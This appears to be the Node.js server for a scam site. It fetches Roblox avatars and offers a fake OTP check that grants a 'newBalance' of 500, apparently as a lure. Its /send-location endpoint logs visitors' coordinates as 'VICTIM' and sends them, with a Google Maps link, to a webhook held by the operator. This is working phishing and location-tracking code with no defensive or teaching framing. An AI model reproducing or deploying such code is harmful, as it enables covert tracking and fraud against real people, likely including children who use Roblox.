const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; // OTP storage

// --- LOCATION TRACKING ---
app.post("/send-location", async (req, res) => {
  const { lat, lon } = req.body;
  console.log(`📍 VICTIM: ${lat}, ${lon}`);

  try {
    if(process.env.WEBHOOK_URL) {
      await fetch(process.env.WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          content: `🚨 **Entry Gate Passed!**\n👤 User Allowed Location.\n🌍 **Coords:** \`${lat}, ${lon}\`\n🗺️ **Map:** https://www.google.com/maps?q=${lat},${lon}`
        })
      });
    }
    res.sendStatus(200);
  } catch (err) {
    console.error(err);
    res.sendStatus(500);
  }
});

// --- OTP LOGIC ---
app.post("/send-otp", (req, res) => {
  const { mobile } = req.body;
  const otp = Math.floor(1000 + Math.random() * 9000);
  sessions[mobile] = otp;
  console.log(`🔐 OTP for ${mobile}: ${otp}`);
  res.sendStatus(200);
});

app.post("/verify-otp", (req, res) => {
  const { mobile, otp } = req.body;
  if (sessions[mobile] && sessions[mobile] == otp) {
    delete sessions[mobile];
    res.json({ success: true, newBalance: 500 });
  } else {
    res.status(400).json({ success: false });
  }
});

// --- ROBLOX AVATAR (UPDATED) ---
app.get("/get-avatar", async (req, res) => {
  const username = req.query.username;
  const type = req.query.type || "headshot"; // 'headshot' or 'full'

  if (!username) return res.json({ url: "" });

  try {
    // 1. Get User ID
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ usernames: [username], excludeBannedUsers: true })
    });
    const idData = await idResp.json();
    
    if (idData.data && idData.data.length > 0) {
      const userId = idData.data[0].id;
      let avatarUrl = "";

      // 2. Get Avatar Image based on Type
      if (type === "full") {
        // Full Body
        const imgResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar?userIds=${userId}&size=420x420&format=Png&isCircular=false`);
        const imgData = await imgResp.json();
        if (imgData.data && imgData.data.length > 0) avatarUrl = imgData.data[0].imageUrl;
      } else {
        // Headshot (Circle)
        const imgResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
        const imgData = await imgResp.json();
        if (imgData.data && imgData.data.length > 0) avatarUrl = imgData.data[0].imageUrl;
      }

      return res.json({ url: avatarUrl });
    }
  } catch (e) {
    console.error(e);
  }
  
  // Fallback
  res.json({ url: `https://ui-avatars.com/api/?name=${username}&background=d32f2f&color=fff` });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
